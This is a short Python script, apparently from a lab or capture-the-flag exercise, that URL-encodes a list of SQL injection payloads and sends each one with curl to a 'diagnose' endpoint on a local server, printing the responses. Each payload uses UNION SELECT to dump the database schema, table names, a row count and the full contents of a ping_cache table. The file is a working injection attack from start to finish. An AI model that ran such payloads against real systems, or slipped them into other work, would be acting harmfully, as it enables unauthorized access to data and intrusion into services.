import subprocess
import urllib.parse

# List all objects in sqlite_master
tests = [
    # Get all table schemas
    "localhost' UNION SELECT sql FROM sqlite_master--",
    # Get all table names and types
    "localhost' UNION SELECT type || ':' || name || ':' || COALESCE(tbl_name, 'N/A') FROM sqlite_master--",
    # Count rows in ping_cache
    "localhost' UNION SELECT COUNT(*) || ' rows' FROM ping_cache--",
    # Get all rows from ping_cache full
    "localhost' UNION SELECT COALESCE(hostname, 'NULL') || '|' || COALESCE(result, 'NULL') FROM ping_cache--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

